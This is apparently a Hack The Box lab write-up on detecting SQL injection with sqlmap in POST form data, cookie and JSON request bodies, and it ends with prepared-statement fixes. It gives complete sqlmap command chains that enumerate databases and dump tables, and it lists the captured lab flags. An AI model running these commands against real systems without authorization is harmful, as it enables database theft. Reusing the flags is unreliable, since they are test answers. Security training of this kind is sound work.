<!-- repo-nav-marker -->
<p align="center"><a href="../"><b>← Complete SQLMap Notes</b></a> · <a href="../../"><b>SQLMap Essentials</b></a></p>

# HTB SQL Injection — SQLMap Practical Cases (POST, Cookie & JSON)

<p align="center">
  <img src="https://img.shields.io/badge/Hack%20The%20Box-SQL%20Injection-9FEF00?style=for-the-badge&logo=hackthebox&logoColor=black" alt="Hack The Box">
  <img src="https://img.shields.io/badge/Focus-SQL%20Injection-critical?style=for-the-badge" alt="SQL Injection">
  <img src="https://img.shields.io/badge/Tool-sqlmap-blue?style=for-the-badge" alt="SQLMap">
</p>

<p align="center">
  <b>Practical notes about detecting SQL Injection in form POST data, Cookie values, and JSON request bodies using SQLMap.</b>
</p>

> **Scope and authorization:** These notes describe the authorized Hack The Box training lab used during my practice. Use SQLMap only on systems you own or have explicit permission to test.

---

## 1. Lab Overview

The lab demonstrates that SQL Injection can occur in different locations of an HTTP request. The vulnerable input does not have to be in the URL.

| Case | Input location | Input format | SQLMap option |
|---|---|---|---|
| Case 2 | HTTP POST body | Form data: `id=1` | `--data` |
| Case 3 | HTTP Cookie header | Cookie: `id=1` | `--cookie` |
| Case 4 | HTTP POST body | JSON: `{"id":1}` | `--data` |

### 1.1 Confirmed findings from my terminal output

| Case | Confirmed finding |
|---|---|
| Case 2 | POST parameter `id` was injectable. SQLMap reported Boolean-based blind, error-based, stacked queries, time-based blind, and UNION query techniques. UNION query: 9 columns. Database: `testdb`. Table `flag2` was dumped. |
| Case 3 | Cookie parameter `id` was injectable. SQLMap reported the same five technique categories. Database: `testdb`. Tables included `flag3` and `users`. The `flag3` table was dumped. |
| Case 4 | JSON POST parameter `id` was injectable. SQLMap reported the same five technique categories. UNION query: 6 columns. Database: `testdb`. Table `flag4` was dumped. |

### 1.2 Flags captured in the lab

| Case | Flag |
|---|---|
| Case 2 — POST | `HTB{700_much_c0n6r475_0n_p057_r3qu357}` |
| Case 3 — Cookie | `HTB{c00k13_m0n573r_15_7h1nk1n6_0f_6r475}` |
| Case 4 — JSON | `HTB{j450n_v00rh335_53nd5_6r475}` |

Keep flags in private study notes if the platform rules require it. Do not publish unrelated personal or sensitive records that may appear in a database dump.

---

## 2. What Is SQL Injection?

SQL Injection (SQLi) is a web application vulnerability. It happens when an application places user input directly into an SQL query without safely separating the input data from the SQL command.

For example, a web application may receive:

```text
id=1
```

The application may use this value to search for a database record. If the application builds the SQL statement by joining strings, an attacker may be able to change the meaning of the query.

### 2.1 Vulnerable coding pattern

The following PHP example is unsafe:

```php
$id = $_POST['id'];

$sql = "SELECT * FROM users WHERE id = " . $id;
$result = mysqli_query($conn, $sql);
```

**Why is this vulnerable?**

- The value comes from the user.
- The value is joined directly into the SQL statement.
- SQL instructions and user data are not kept separate.
- An attacker may change the query logic by supplying specially crafted input.

The same risk exists when input comes from a Cookie or JSON body. The input location does not make the value trusted.

### 2.2 Main causes

- Building SQL statements using string concatenation.
- Not using prepared statements or parameterized queries.
- Trusting user input without server-side validation.
- Assuming Cookie values are safe because the browser sends them.
- Assuming JSON input is safe because it follows a structured format.
- Giving the web application's database account more permissions than it needs.

### 2.3 Possible impact

Depending on the database account's permissions and the vulnerable query, SQL Injection may allow an attacker to:

- Read information that should be private.
- Access usernames, email addresses, or password hashes.
- Change or delete database records.
- Bypass some application checks.
- Affect application availability.
- Access data belonging to other users.

The actual impact depends on the application, database configuration, and database account privileges.

---

## 3. Lab Setup

Use the current target address shown in the HTB lab. The IP address and port can change after restarting the target.

```bash
export TARGET="http://<CURRENT-TARGET-IP>:<CURRENT-PORT>"
echo "$TARGET"
sqlmap --version
```

Install SQLMap on Kali Linux if it is not already installed:

```bash
sudo apt update
sudo apt install sqlmap
```

Useful help commands:

```bash
sqlmap -h
sqlmap --hh
```

- `-h` displays basic help.
- `--hh` displays advanced help.

> Replace `<CURRENT-TARGET-IP>` and `<CURRENT-PORT>` with the active HTB target details. Do not use an old target address from a previous session.

---

## 4. Important SQLMap Options

| Option | Meaning |
|---|---|
| `-u` | Sets the target URL. |
| `--data` | Sends data in the HTTP POST body. |
| `--cookie` | Supplies Cookie header values. |
| `-p` | Selects the parameter to test. |
| `--level` | Controls the number and range of tests SQLMap performs. |
| `--risk` | Controls the risk level of test payloads. |
| `--batch` | Uses default answers for interactive prompts. |
| `--current-db` | Displays the current database name. |
| `-D` | Selects a database. |
| `--tables` | Lists tables in a database. |
| `-T` | Selects a table. |
| `--columns` | Lists columns in a table. |
| `--dump` | Retrieves records from a selected table. |

Example command structure:

```bash
sqlmap -u "<URL>" [REQUEST-OPTIONS] -p <PARAMETER> --batch
```

`--batch` answers prompts automatically using default choices. It does not skip the SQL Injection tests.

---

## 5. Case 2 — SQL Injection in POST Form Data

### 5.1 Understand the HTTP request

The vulnerable parameter was `id`, sent in the HTTP POST body as form data.

Example request data:

```text
id=1
```

This is not a URL query parameter. It is POST body data, so SQLMap must receive it using `--data`.

### 5.2 Detect the vulnerability

```bash
sqlmap -u "$TARGET/case2.php" \
  --data="id=1" \
  -p id \
  --batch
```

**Command explanation:**

- `-u "$TARGET/case2.php"` — selects the Case 2 page.
- `--data="id=1"` — sends the form data in a POST request.
- `-p id` — tells SQLMap to test the `id` parameter.
- `--batch` — automatically answers prompts using default options.

### 5.3 Vulnerability detection results

SQLMap reported five SQL Injection techniques:

| Technique | Simple explanation |
|---|---|
| Boolean-based blind | SQLMap changes a condition and compares the application's true/false responses. |
| Error-based | Database error behaviour can reveal information from the query. |
| Stacked queries | The database may process more than one SQL statement in a request, depending on the database and driver. |
| Time-based blind | SQLMap checks whether a condition causes a response delay. |
| UNION query | A `UNION` operation may combine results from another `SELECT` query with the original query. |

SQLMap identified the MySQL/MariaDB database family and reported a UNION query with **9 columns** for this case.

### 5.4 Identify the current database

```bash
sqlmap -u "$TARGET/case2.php" \
  --data="id=1" \
  -p id \
  --current-db \
  --batch
```

Confirmed database:

```text
testdb
```

### 5.5 List database tables

```bash
sqlmap -u "$TARGET/case2.php" \
  --data="id=1" \
  -p id \
  -D testdb \
  --tables \
  --batch
```

The lab contained the `flag2` table.

### 5.6 View table columns

```bash
sqlmap -u "$TARGET/case2.php" \
  --data="id=1" \
  -p id \
  -D testdb \
  -T flag2 \
  --columns \
  --batch
```

The terminal output identified the `flag2` table columns, including `id` and `content`.

### 5.7 Retrieve table data

```bash
sqlmap -u "$TARGET/case2.php" \
  --data="id=1" \
  -p id \
  -D testdb \
  -T flag2 \
  --dump \
  --batch
```

**Captured flag:**

```text
HTB{700_much_c0n6r475_0n_p057_r3qu357}
```

### 5.8 Main lesson from Case 2

When a value is sent as normal form data in the POST body, use `--data`. Do not use `--cookie` or assume that the value is in the URL.

---

## 6. Case 3 — SQL Injection in a Cookie

### 6.1 Understand the HTTP request

The vulnerable value was sent in the Cookie header:

```http
Cookie: id=1
```

A Cookie is part of the HTTP request headers. It is different from a POST body parameter.

### 6.2 Why did the first attempt fail?

The first attempt did not identify a parameter for testing. The reason in this exercise was that the Cookie parameter was not included in the default test coverage.

SQLMap's `--level` option controls how many tests and request locations are checked. Increasing the level to `2` allowed SQLMap to test the Cookie input in this lab.

### 6.3 Detect SQL Injection in the Cookie

```bash
sqlmap -u "$TARGET/case3.php" \
  --cookie="id=1" \
  -p id \
  --level=2 \
  --batch
```

**Command explanation:**

- `--cookie="id=1"` — sends the value in the Cookie header.
- `-p id` — focuses on the Cookie parameter named `id`.
- `--level=2` — increases test coverage to include the Cookie parameter in this exercise.
- `--batch` — answers prompts automatically.

### 6.4 Confirmed detection results

SQLMap identified:

```text
Parameter: id (Cookie)
```

It reported the following techniques:

- Boolean-based blind
- Error-based
- Stacked queries
- Time-based blind
- UNION query

The detected database family was MySQL/MariaDB. The UNION query was reported as having **9 columns**.

### 6.5 Identify the current database

```bash
sqlmap -u "$TARGET/case3.php" \
  --cookie="id=1" \
  -p id \
  --level=2 \
  --current-db \
  --batch
```

Confirmed database:

```text
testdb
```

### 6.6 Enumerate database tables

```bash
sqlmap -u "$TARGET/case3.php" \
  --cookie="id=1" \
  -p id \
  --level=2 \
  -D testdb \
  --tables \
  --batch
```

The output listed:

```text
flag3
users
```

### 6.7 Inspect columns and dump the flag table

```bash
sqlmap -u "$TARGET/case3.php" \
  --cookie="id=1" \
  -p id \
  --level=2 \
  -D testdb \
  -T flag3 \
  --columns \
  --batch
```

Then retrieve the table data:

```bash
sqlmap -u "$TARGET/case3.php" \
  --cookie="id=1" \
  -p id \
  --level=2 \
  -D testdb \
  -T flag3 \
  --dump \
  --batch
```

**Captured flag:**

```text
HTB{c00k13_m0n573r_15_7h1nk1n6_0f_6r475}
```

### 6.8 Main lesson from Case 3

When the input is inside a Cookie header, use `--cookie`. If SQLMap does not find the Cookie parameter with the default test level, inspect the request and consider a suitable higher `--level`.

**Security note:** Cookies are controlled by the client and can be modified. Never trust a Cookie value when building an SQL query.

---

## 7. Case 4 — SQL Injection in a JSON POST Body

### 7.1 Understand the HTTP request

The vulnerable parameter was inside a JSON request body:

```json
{
  "id": 1
}
```

This is different from form data such as:

```text
id=1
```

The request body uses JSON format, so the JSON structure must be supplied to SQLMap.

### 7.2 Detect SQL Injection in JSON

```bash
sqlmap -u "$TARGET/case4.php" \
  --method=POST \
  --data='{"id":1}' \
  --headers="Content-Type: application/json" \
  -p id \
  --batch
```

**Command explanation:**

- `--method=POST` — sends a POST request.
- `--data='{"id":1}'` — supplies the JSON request body.
- `--headers="Content-Type: application/json"` — tells the server that the body contains JSON.
- `-p id` — selects the JSON field named `id`.
- `--batch` — automatically answers prompts.

SQLMap recognized the JSON body and identified the JSON `id` field as the injection point.

### 7.3 Confirmed detection results

SQLMap reported:

- Boolean-based blind
- Error-based
- Stacked queries
- Time-based blind
- UNION query

The detected database family was MySQL/MariaDB. The UNION query was reported as having **6 columns** in this case.

The column count is specific to the tested query. It should not be assumed to be the same for other endpoints.

### 7.4 Identify the current database

```bash
sqlmap -u "$TARGET/case4.php" \
  --method=POST \
  --data='{"id":1}' \
  --headers="Content-Type: application/json" \
  -p id \
  --current-db \
  --batch
```

Confirmed database:

```text
testdb
```

### 7.5 List database tables

```bash
sqlmap -u "$TARGET/case4.php" \
  --method=POST \
  --data='{"id":1}' \
  --headers="Content-Type: application/json" \
  -p id \
  -D testdb \
  --tables \
  --batch
```

The output listed:

```text
flag4
users
```

### 7.6 Inspect columns and dump the flag table

```bash
sqlmap -u "$TARGET/case4.php" \
  --method=POST \
  --data='{"id":1}' \
  --headers="Content-Type: application/json" \
  -p id \
  -D testdb \
  -T flag4 \
  --columns \
  --batch
```

Retrieve the records:

```bash
sqlmap -u "$TARGET/case4.php" \
  --method=POST \
  --data='{"id":1}' \
  --headers="Content-Type: application/json" \
  -p id \
  -D testdb \
  -T flag4 \
  --dump \
  --batch
```

**Captured flag:**

```text
HTB{j450n_v00rh335_53nd5_6r475}
```

### 7.7 Main lesson from Case 4

JSON is still user-controlled input. A JSON body must be handled safely by the server. The application must not directly join JSON values into SQL statements.

---

## 8. Understanding the SQL Injection Techniques

SQLMap found multiple techniques in these cases. The following explanations describe what each technique means.

### 8.1 Boolean-based Blind SQL Injection

The application may not display database errors or query results. SQLMap sends conditions that should produce different responses.

For example, the application response may differ depending on whether a database condition is true or false. SQLMap compares these responses to infer information.

**Main point:** Information is discovered by comparing application behaviour.

### 8.2 Error-based SQL Injection

The application or database returns an error that reveals information about the query or database.

**Main point:** Database error messages may disclose information that should not be visible to users.

### 8.3 Stacked Queries

Some database configurations and drivers allow more than one SQL statement to be processed in a request.

**Main point:** If supported, an injection may affect more than the original SQL statement.

### 8.4 Time-based Blind SQL Injection

The application may not show a different page or error. Instead, SQLMap checks whether a condition causes a measurable delay.

**Main point:** Response time can provide information even when query results are hidden.

### 8.5 UNION-based SQL Injection

The SQL `UNION` operator combines the results of compatible `SELECT` statements.

**Main point:** If the vulnerable query and output are suitable, data from another query may appear in the application's response.

---

## 9. Why the Three Commands Are Different

| Feature | Case 2 | Case 3 | Case 4 |
|---|---|---|---|
| Request location | POST body | Cookie header | POST body |
| Data format | Form data | Cookie | JSON |
| Main SQLMap option | `--data` | `--cookie` | `--data` |
| Parameter | `id` | `id` | JSON `id` |
| Test level used | Default | `--level=2` | Default |
| Database | `testdb` | `testdb` | `testdb` |
| Flag table | `flag2` | `flag3` | `flag4` |
| UNION column count | 9 | 9 | 6 |

**Important lesson:** Always inspect the actual HTTP request before choosing SQLMap options. The location and format of the input determine how the request should be represented.

---

## 10. Common Errors and How to Fix Them

### 10.1 Using `--table` instead of `--tables`

Incorrect:

```bash
sqlmap ... -D testdb --table
```

Correct:

```bash
sqlmap ... -D testdb --tables
```

Use `--tables` to list all tables in the selected database.

### 10.2 Misspelling `--columns`

Incorrect:

```bash
--coloumns
```

Correct:

```bash
--columns
```

The correct spelling is `columns`.

### 10.3 Using `--Cookie` instead of `--cookie`

Incorrect:

```bash
--Cookie="id=1"
```

Correct:

```bash
--cookie="id=1"
```

Use the documented lowercase option `--cookie`.

### 10.4 Using an invalid `--bump` option

If SQLMap reports that `--bump` is an unknown or invalid option, remove it. Do not add undocumented switches to a command without checking SQLMap help.

```bash
sqlmap -h
```

### 10.5 Stopping at an interactive prompt

If the process stops because `q` was selected, run the command again and use `--batch` when the default answers are appropriate.

Remember that `--batch` does not guarantee a successful test; it only handles prompts.

### 10.6 No parameter found

Possible reasons:

- The input is not in the URL.
- The POST body was not supplied.
- The Cookie header was not supplied.
- The wrong parameter name was selected.
- The current test level did not include the input location.

**How to troubleshoot:**

1. Open the browser Developer Tools.
2. Select the **Network** tab.
3. Send the request again.
4. Inspect the request URL, method, headers, and body.
5. Select the matching SQLMap option: `--data` or `--cookie`.
6. Check the parameter name carefully.

### 10.7 Connection refused or target not responding

Possible reasons:

- The HTB target has stopped.
- The lab has been reset.
- The IP address or port has changed.
- The endpoint is temporarily unavailable.

Check the active target information in HTB and update the `TARGET` variable.

---

## 11. How to Fix SQL Injection

The most important defence against SQL Injection is **prepared statements with parameterized queries**.

Input validation is useful, but it is not a replacement for parameterized queries.

### 11.1 Vulnerable PHP example

```php
$id = $_POST['id'];

$sql = "SELECT * FROM users WHERE id = " . $id;
$result = mysqli_query($conn, $sql);
```

This code is unsafe because it joins user input directly into the SQL statement.

### 11.2 Secure fix using MySQLi prepared statements

```php
<?php
$conn = new mysqli("localhost", "app_user", "strong_password", "app_db");

if ($conn->connect_error) {
    http_response_code(500);
    exit("Database connection failed");
}

$id = filter_input(INPUT_POST, "id", FILTER_VALIDATE_INT);

if ($id === false || $id === null) {
    http_response_code(400);
    exit("Invalid ID");
}

$stmt = $conn->prepare("SELECT id, username FROM users WHERE id = ?");
$stmt->bind_param("i", $id);
$stmt->execute();

$result = $stmt->get_result();

while ($row = $result->fetch_assoc()) {
    echo htmlspecialchars($row["username"], ENT_QUOTES, "UTF-8");
}

$stmt->close();
$conn->close();
?>
```

**Why is this safer?**

- The SQL query structure is defined first.
- The `?` placeholder represents a value.
- `bind_param()` sends the value separately from the SQL command.
- The integer validation checks that the input has the expected type.
- `htmlspecialchars()` helps safely display returned text in HTML.

### 11.3 Securely handle a Cookie value

A Cookie is still untrusted input. Validate it and use a prepared statement.

```php
<?php
$conn = new mysqli("localhost", "app_user", "strong_password", "app_db");

if ($conn->connect_error) {
    http_response_code(500);
    exit("Database connection failed");
}

$id = filter_var(
    $_COOKIE["id"] ?? null,
    FILTER_VALIDATE_INT
);

if ($id === false || $id === null) {
    http_response_code(400);
    exit("Invalid Cookie value");
}

$stmt = $conn->prepare("SELECT id, username FROM users WHERE id = ?");
$stmt->bind_param("i", $id);
$stmt->execute();

$result = $stmt->get_result();

while ($row = $result->fetch_assoc()) {
    echo htmlspecialchars($row["username"], ENT_QUOTES, "UTF-8");
}

$stmt->close();
$conn->close();
?>
```

**Important:** Cookie security flags such as `HttpOnly`, `Secure`, and `SameSite` help protect cookies in the browser, but they do not prevent SQL Injection. Parameterized queries are still required.

### 11.4 Securely handle a JSON request

```php
<?php
$conn = new mysqli("localhost", "app_user", "strong_password", "app_db");

if ($conn->connect_error) {
    http_response_code(500);
    exit("Database connection failed");
}

$input = json_decode(file_get_contents("php://input"), true);

if (!is_array($input) || !isset($input["id"])) {
    http_response_code(400);
    exit("Invalid JSON input");
}

$id = filter_var($input["id"], FILTER_VALIDATE_INT);

if ($id === false || $id === null) {
    http_response_code(400);
    exit("Invalid ID");
}

$stmt = $conn->prepare("SELECT id, username FROM users WHERE id = ?");
$stmt->bind_param("i", $id);
$stmt->execute();

$result = $stmt->get_result();

while ($row = $result->fetch_assoc()) {
    echo htmlspecialchars($row["username"], ENT_QUOTES, "UTF-8");
}

$stmt->close();
$conn->close();
?>
```

**Why is this safer?**

- `json_decode()` reads the JSON request body.
- The application checks that the expected `id` field exists.
- The value is validated as an integer.
- The prepared statement keeps the value separate from SQL syntax.

> These are example patterns. In a real application, use environment-based database credentials, proper error logging, appropriate response handling, and the database library supported by the application.

---

## 12. Additional Security Recommendations

1. **Use prepared statements:** Keep SQL commands and user data separate.
2. **Validate input on the server:** Check type, length, and allowed values.
3. **Use least-privilege database accounts:** The application should only have the permissions it needs.
4. **Hide detailed database errors:** Show safe messages to users and keep technical details in protected server logs.
5. **Protect sensitive data:** Do not store passwords as plain text. Use a suitable password-hashing function.
6. **Review every input source:** Check URL parameters, POST bodies, JSON, Cookies, and headers.
7. **Keep software updated:** Update frameworks, database drivers, and dependencies.
8. **Monitor suspicious activity:** Review unusual requests and database errors.

---

## 13. Security Impact Summary

| Finding | Possible impact | Recommended fix |
|---|---|---|
| POST form SQL Injection | User-controlled form values may alter database queries. | Prepared statements and server-side validation. |
| Cookie SQL Injection | A modified Cookie value may alter database queries. | Treat Cookie values as untrusted; validate and use prepared statements. |
| JSON SQL Injection | JSON fields may alter database queries if joined unsafely. | Parse JSON safely and use prepared statements. |
| Database errors exposed | Technical details may help an attacker understand the database. | Return generic errors and log details securely. |
| Excessive DB permissions | An injection may have a larger impact. | Apply least-privilege database permissions. |

---

## 14. Learning Checklist

### Case 2 — POST Form Data

- [x] Identified `id` in the POST body.
- [x] Used `--data="id=1"`.
- [x] Focused testing with `-p id`.
- [x] Identified the MySQL/MariaDB database family.
- [x] Identified the current database as `testdb`.
- [x] Retrieved the `flag2` table data.
- [x] Captured the Case 2 flag.

### Case 3 — Cookie

- [x] Identified `id=1` in the Cookie header.
- [x] Understood why a higher test level was needed.
- [x] Used `--cookie="id=1"`.
- [x] Used `--level=2`.
- [x] Identified the current database as `testdb`.
- [x] Found the `flag3` table.
- [x] Retrieved the `flag3` table data.
- [x] Captured the Case 3 flag.

### Case 4 — JSON

- [x] Identified `id` in the JSON request body.
- [x] Used `--data` with JSON format.
- [x] Set the JSON Content-Type header.
- [x] Identified the current database as `testdb`.
- [x] Found the `flag4` table.
- [x] Retrieved the `flag4` table data.
- [x] Captured the Case 4 flag.

### Security understanding

- [x] Understand the five SQL Injection techniques reported by SQLMap.
- [x] Understand the difference between POST, Cookie, and JSON inputs.
- [x] Understand why string concatenation is dangerous.
- [x] Understand how prepared statements prevent SQL Injection.
- [x] Understand the importance of least-privilege database accounts.

---

## 15. Final Key Takeaways

- SQL Injection can happen in different parts of an HTTP request.
- Form POST data, Cookie values, and JSON fields are all untrusted input.
- Use `--data` for POST body data.
- Use `--cookie` for Cookie values.
- Use the correct Content-Type header for JSON requests.
- Inspect the HTTP request before creating a SQLMap command.
- `--level` changes SQLMap's test coverage.
- `--current-db`, `--tables`, `--columns`, and `--dump` support database enumeration.
- SQLMap output should be read carefully; a preliminary message is not always final proof.
- Prepared statements are the primary defence against SQL Injection.
- Input validation, safe error handling, and least-privilege permissions provide additional protection.

---

<p align="center">
  <b>Documented as part of my cybersecurity learning journey.</b><br>
  <i>Learn • Practise • Document • Improve</i>
</p>
